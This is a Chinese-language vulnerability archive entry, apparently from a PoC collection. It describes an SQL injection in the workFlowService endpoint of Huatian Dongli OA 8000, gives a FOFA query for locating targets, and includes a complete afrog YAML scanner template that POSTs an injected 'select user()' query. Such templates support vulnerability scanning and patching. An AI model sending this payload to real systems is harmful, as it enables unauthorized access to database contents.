---
title: 'oa8000-workflowservice-sql-inject: 华天动力OA 8000版 workFlowService SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 华天动力
product: 华天动力OA 8000版workFlowService
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/oa8000-workflowservice-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/M5tygmsQMXEMb9EE6g8tFAQGRvOJ9HmBx0GMvp-6enblx12W6Zw4MCloPf42Kw1SCcb9TWsg3JKdNHSF_J5jlVQGUX0tELIvLgX61XBruI0PohTnrsotKlIxNpguQkkLzGG-aJMx0XJl1w
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA-8000%E7%89%88-workFlowService-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.gm7.org/archives/20796
- https://stack.chaitin.com/vuldb/detail/367edaa1-af7e-4e3d-92bf-c3509b2fc1d8
- https://security.bnu.edu.cn/ldgg/119165.html
- https://avd.aliyun.com/detail?id=AVD-2022-1343461
- https://cn-sec.com/archives/4787008.html
- https://www.gm7.org/archives/17966
- https://yaklang.com/Yaklab/wiki/DetectionPlug-in/HTDLOA/
- https://github.com/qingchenhh/qc_poc/blob/main/%E4%B8%80%E4%BA%9B%E4%B9%B1%E4%B8%83%E5%85%AB%E7%B3%9F%E7%9A%84POC.md
- https://cn-sec.com/archives/3601585.html
---

# oa8000-workflowservice-sql-inject: 华天动力OA 8000版 workFlowService SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/M5tygmsQMXEMb9EE6g8tFAQGRvOJ9HmBx0GMvp-6enblx12W6Zw4MCloPf42Kw1SCcb9TWsg3JKdNHSF_J5jlVQGUX0tELIvLgX61XBruI0PohTnrsotKlIxNpguQkkLzGG-aJMx0XJl1w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：华天动力OA 8000版workFlowService
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

华天动力OA 8000版 workFlowService接口存在SQL注入漏洞，攻击者通过漏洞可获取数据库敏感信息fofa: app="华天动力-OA8000"

## PoC

```yaml
id: oa8000-workflowservice-sql-inject

info:
  name: 华天动力OA 8000版 workFlowService SQL注入漏洞
  author: zan8in
  severity: high
  description: |-
    华天动力OA 8000版 workFlowService接口存在SQL注入漏洞，攻击者通过漏洞可获取数据库敏感信息
    fofa: app="华天动力-OA8000"
  tags: oa,sql-inject
  created: 2024/06/25

rules:
  r0:
    request:
      method: POST
      path: /OAapp/bfapp/buffalo/workFlowService
      body: |
        <buffalo-call> 
        <method>getDataListForTree</method> 
        <string>select user()</string> 
        </buffalo-call>
    expression: response.status == 200 && response.body.bcontains(b'<buffalo-reply>') && response.body.bcontains(b'user()')
expression: r0()
```

独立文件：[`pocs/2025/2025_oa8000-workflowservice-sql-inject-华天动力oa-8000版-workflowservice-sql注入漏洞.yaml`](../../pocs/2025/2025_oa8000-workflowservice-sql-inject-华天动力oa-8000版-workflowservice-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/oa8000-workflowservice-sql-inject.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA-8000%E7%89%88-workFlowService-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.gm7.org/archives/20796
- https://stack.chaitin.com/vuldb/detail/367edaa1-af7e-4e3d-92bf-c3509b2fc1d8
- https://security.bnu.edu.cn/ldgg/119165.html
- https://avd.aliyun.com/detail?id=AVD-2022-1343461
- https://cn-sec.com/archives/4787008.html
- https://www.gm7.org/archives/17966
- https://yaklang.com/Yaklab/wiki/DetectionPlug-in/HTDLOA/
- https://github.com/qingchenhh/qc_poc/blob/main/%E4%B8%80%E4%BA%9B%E4%B9%B1%E4%B8%83%E5%85%AB%E7%B3%9F%E7%9A%84POC.md
- https://cn-sec.com/archives/3601585.html
